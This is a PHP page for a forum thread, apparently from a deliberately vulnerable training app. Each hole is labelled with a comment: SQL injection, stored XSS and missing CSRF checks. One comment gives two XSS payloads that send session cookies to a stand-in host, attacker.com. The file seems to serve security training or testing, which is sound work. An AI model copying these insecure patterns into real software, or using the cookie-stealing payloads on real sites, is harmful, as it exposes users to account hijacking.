<?php
require_once __DIR__ . '/../config/database.php';

$thread_id = intval($_GET['id'] ?? 0);
if (!$thread_id) redirect(SITE_URL . '/pages/forum.php');

// Get thread
// [VULN: CWE-89] SQL Injection via GET parameter (before intval - if developer removes intval)
$thread = $conn->query("SELECT t.*, u.username, u.avatar, u.role, u.reputation, u.joined_at, u.bio,
    c.name as cat_name, c.slug as cat_slug, c.color as cat_color
    FROM threads t
    JOIN users u ON u.id = t.user_id
    JOIN categories c ON c.id = t.category_id
    WHERE t.id = $thread_id")->fetch_assoc();

if (!$thread) {
    http_response_code(404);
    include __DIR__ . '/../includes/header.php';
    echo '<div class="container"><div class="empty-state"><h2>Thread not found</h2></div></div>';
    include __DIR__ . '/../includes/footer.php';
    exit;
}

// Increment views
$conn->query("UPDATE threads SET views = views + 1 WHERE id = $thread_id");

$page_title = $thread['title'];

// Get replies
$posts = $conn->query("
    SELECT p.*, u.username, u.avatar, u.role, u.reputation, u.joined_at, u.bio
    FROM posts p
    JOIN users u ON u.id = p.user_id
    WHERE p.thread_id = $thread_id
    ORDER BY p.created_at ASC
");

// Handle new reply
$reply_error = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['reply'])) {
    if (!isLoggedIn()) {
        redirect(SITE_URL . '/pages/login.php');
    }
    
    if ($thread['is_locked']) {
        $reply_error = 'This thread is locked and cannot receive new replies.';
    } else {
        $content = $_POST['content'] ?? '';
        // [VULN: CWE-352] No CSRF token check
        // [VULN: CWE-79] No sanitization - Stored XSS
        // Payload: <script>document.location='http://attacker.com/steal?c='+document.cookie</script>
        // Payload: <img src=x onerror="fetch('http://attacker.com/?c='+document.cookie)">
        
        if (strlen(trim($content)) < 10) {
            $reply_error = 'Reply must be at least 10 characters.';
        } else {
            $uid = $_SESSION['user_id'];
            // [VULN: CWE-89] Content injected directly (no prepared statement)
            $content_escaped = $conn->real_escape_string($content); // partially mitigated but XSS still present on output
            $conn->query("INSERT INTO posts (thread_id, user_id, content) VALUES ($thread_id, $uid, '$content_escaped')");
            
            // Update reputation
            $conn->query("UPDATE users SET reputation = reputation + 5 WHERE id = $uid");
            
            redirect(SITE_URL . "/pages/thread.php?id=$thread_id#reply-" . $conn->insert_id);
        }
    }
}

include __DIR__ . '/../includes/header.php';
?>

<main class="thread-page">
    <div class="container thread-layout">
        <div class="thread-main">
            <!-- Breadcrumb -->
            <nav class="breadcrumb">
                <a href="<?= SITE_URL ?>/pages/forum.php">Forum</a>
                <span>›</span>
                <a href="<?= SITE_URL ?>/pages/forum.php?cat=<?= $thread['cat_slug'] ?>" 
                   style="color: <?= $thread['cat_color'] ?>"><?= htmlspecialchars($thread['cat_name']) ?></a>
                <span>›</span>
                <span><?= htmlspecialchars(substr($thread['title'], 0, 40)) ?>...</span>
            </nav>

            <!-- Thread header -->
            <div class="thread-header-card">
                <h1 class="thread-title-h1"><?= htmlspecialchars($thread['title']) ?></h1>
                <div class="thread-header-meta">
                    <span class="cat-badge" style="background: <?= $thread['cat_color'] ?>20; color: <?= $thread['cat_color'] ?>; border-color: <?= $thread['cat_color'] ?>40">
                        <?= htmlspecialchars($thread['cat_name']) ?>
                    </span>
                    <?php if ($thread['is_locked']): ?>
                    <span class="badge-locked">🔒 Locked</span>
                    <?php endif; ?>
                    <?php if ($thread['is_pinned']): ?>
                    <span class="badge-pin">📌 Pinned</span>
                    <?php endif; ?>
                    <span class="thread-views">
                        <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg>
                        <?= formatNumber($thread['views']) ?> views
                    </span>
                </div>
            </div>

            <!-- Original post -->
            <div class="post-card post-original" id="post-original">
                <div class="post-author">
                    <img src="<?= UPLOAD_URL . $thread['avatar'] ?>" alt="" class="post-avatar">
                    <div class="author-info">
                        <a href="<?= SITE_URL ?>/pages/profile.php?id=<?= $thread['user_id'] ?>" class="author-name">
                            <?= htmlspecialchars($thread['username']) ?>
                        </a>
                        <span class="author-role author-role-<?= $thread['role'] ?>"><?= ucfirst($thread['role']) ?></span>
                        <span class="author-rep">⚡ <?= number_format($thread['reputation']) ?></span>
                    </div>
                    <div class="post-time"><?= timeAgo($thread['created_at']) ?></div>
                </div>
                <div class="post-body">
                    <!-- [VULN: CWE-79] Stored XSS - content rendered without sanitization -->
                    <!-- nl2br converts newlines but DOES NOT sanitize HTML -->
                    <div class="post-content"><?= nl2br($thread['content']) ?></div>
                </div>
                <div class="post-actions">
                    <button class="action-btn">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 9V5a3 3 0 0 0-3-3l-4 9v11h11.28a2 2 0 0 0 2-1.7l1.38-9a2 2 0 0 0-2-2.3H14z"/></svg>
                        Upvote
                    </button>
                    <button class="action-btn" onclick="quotePost('<?= htmlspecialchars($thread['username']) ?>', this)">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 17 4 12 9 7"/><path d="M20 18v-2a4 4 0 0 0-4-4H4"/></svg>
                        Quote
                    </button>
                    <a href="<?= SITE_URL ?>/pages/messages.php?compose=1&to=<?= $thread['user_id'] ?>" class="action-btn">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/></svg>
                        Message
                    </a>
                    <?php if (isLoggedIn() && ($_SESSION['role'] === 'admin' || $_SESSION['role'] === 'moderator')): ?>
                    <button class="action-btn action-danger">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="3 6 5 6 21 6"/><path d="M19 6v14a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6m3 0V4a1 1 0 0 1 1-1h4a1 1 0 0 1 1 1v2"/></svg>
                        Delete
                    </button>
                    <?php endif; ?>
                </div>
            </div>

            <!-- Replies -->
            <?php 
            $reply_num = 1;
            while ($post = $posts->fetch_assoc()): 
            ?>
            <div class="post-card" id="reply-<?= $post['id'] ?>">
                <div class="post-author">
                    <img src="<?= UPLOAD_URL . $post['avatar'] ?>" alt="" class="post-avatar">
                    <div class="author-info">
                        <a href="<?= SITE_URL ?>/pages/profile.php?id=<?= $post['user_id'] ?>" class="author-name">
                            <?= htmlspecialchars($post['username']) ?>
                        </a>
                        <span class="author-role author-role-<?= $post['role'] ?>"><?= ucfirst($post['role']) ?></span>
                        <span class="author-rep">⚡ <?= number_format($post['reputation']) ?></span>
                    </div>
                    <div class="post-num">#<?= $reply_num++ ?></div>
                    <div class="post-time"><?= timeAgo($post['created_at']) ?></div>
                </div>
                <div class="post-body">
                    <!-- [VULN: CWE-79] Stored XSS - no output encoding -->
                    <div class="post-content"><?= nl2br($post['content']) ?></div>
                </div>
                <div class="post-actions">
                    <button class="action-btn upvote-btn" data-id="<?= $post['id'] ?>">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 9V5a3 3 0 0 0-3-3l-4 9v11h11.28a2 2 0 0 0 2-1.7l1.38-9a2 2 0 0 0-2-2.3H14z"/></svg>
                        <?= $post['upvotes'] ?> Upvotes
                    </button>
                    <?php if ($post['is_solution']): ?>
                    <span class="solution-badge">✅ Solution</span>
                    <?php endif; ?>
                    <button class="action-btn" onclick="quotePost('<?= htmlspecialchars($post['username']) ?>', this)">
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 17 4 12 9 7"/><path d="M20 18v-2a4 4 0 0 0-4-4H4"/></svg>
                        Quote
                    </button>
                </div>
            </div>
            <?php endwhile; ?>

            <!-- Reply form -->
            <?php if (isLoggedIn() && !$thread['is_locked']): ?>
            <div class="reply-form-card">
                <h3>Post a Reply</h3>
                <?php if ($reply_error): ?>
                <div class="alert alert-error"><?= $reply_error ?></div>
                <?php endif; ?>
                <form method="POST">
                    <textarea name="content" class="reply-textarea" 
                              placeholder="Share your thoughts, code snippets, or solutions..." 
                              rows="8" required></textarea>
                    <div class="reply-form-footer">
                        <span class="format-hint">Markdown supported · <code>code</code> with backticks</span>
                        <button type="submit" name="reply" class="btn btn-primary">Post Reply</button>
                    </div>
                </form>
            </div>
            <?php elseif (!isLoggedIn()): ?>
            <div class="login-to-reply">
                <p>You must be signed in to reply.</p>
                <a href="<?= SITE_URL ?>/pages/login.php" class="btn btn-primary">Sign In to Reply</a>
            </div>
            <?php else: ?>
            <div class="thread-locked-notice">🔒 This thread is locked and no longer accepts replies.</div>
            <?php endif; ?>
        </div>

        <!-- Sidebar -->
        <aside class="thread-sidebar">
            <div class="sidebar-card">
                <h3 class="sidebar-title">Thread Info</h3>
                <div class="thread-stats-list">
                    <div class="ts-item">
                        <span>Replies</span>
                        <strong><?= $posts->num_rows ?></strong>
                    </div>
                    <div class="ts-item">
                        <span>Views</span>
                        <strong><?= formatNumber($thread['views']) ?></strong>
                    </div>
                    <div class="ts-item">
                        <span>Created</span>
                        <strong><?= date('M j, Y', strtotime($thread['created_at'])) ?></strong>
                    </div>
                </div>
            </div>
            <div class="sidebar-card">
                <h3 class="sidebar-title">About Author</h3>
                <div class="mini-profile">
                    <img src="<?= UPLOAD_URL . $thread['avatar'] ?>" class="mini-avatar" alt="">
                    <div>
                        <a href="<?= SITE_URL ?>/pages/profile.php?id=<?= $thread['user_id'] ?>" class="mini-name">
                            <?= htmlspecialchars($thread['username']) ?>
                        </a>
                        <div class="mini-rep">⚡ <?= number_format($thread['reputation']) ?> rep</div>
                    </div>
                </div>
                <?php if ($thread['bio']): ?>
                <p class="mini-bio"><?= htmlspecialchars($thread['bio']) ?></p>
                <?php endif; ?>
            </div>
        </aside>
    </div>
</main>

<script>
function quotePost(username, btn) {
    const postCard = btn.closest('.post-card');
    const content = postCard.querySelector('.post-content').innerText;
    const textarea = document.querySelector('.reply-textarea');
    if (textarea) {
        const quote = `> **${username}** wrote:\n> ${content.split('\n').join('\n> ')}\n\n`;
        textarea.value = quote + textarea.value;
        textarea.focus();
        textarea.scrollIntoView({ behavior: 'smooth' });
    }
}

// Upvote handler
document.querySelectorAll('.upvote-btn').forEach(btn => {
    btn.addEventListener('click', function() {
        const id = this.dataset.id;
        // [VULN: CWE-352] No CSRF token in AJAX request
        fetch(`<?= SITE_URL ?>/api/vote.php?post_id=${id}`)
            .then(r => r.json())
            .then(d => { if(d.success) this.classList.add('upvoted'); });
    });
});
</script>

<?php include __DIR__ . '/../includes/footer.php'; ?>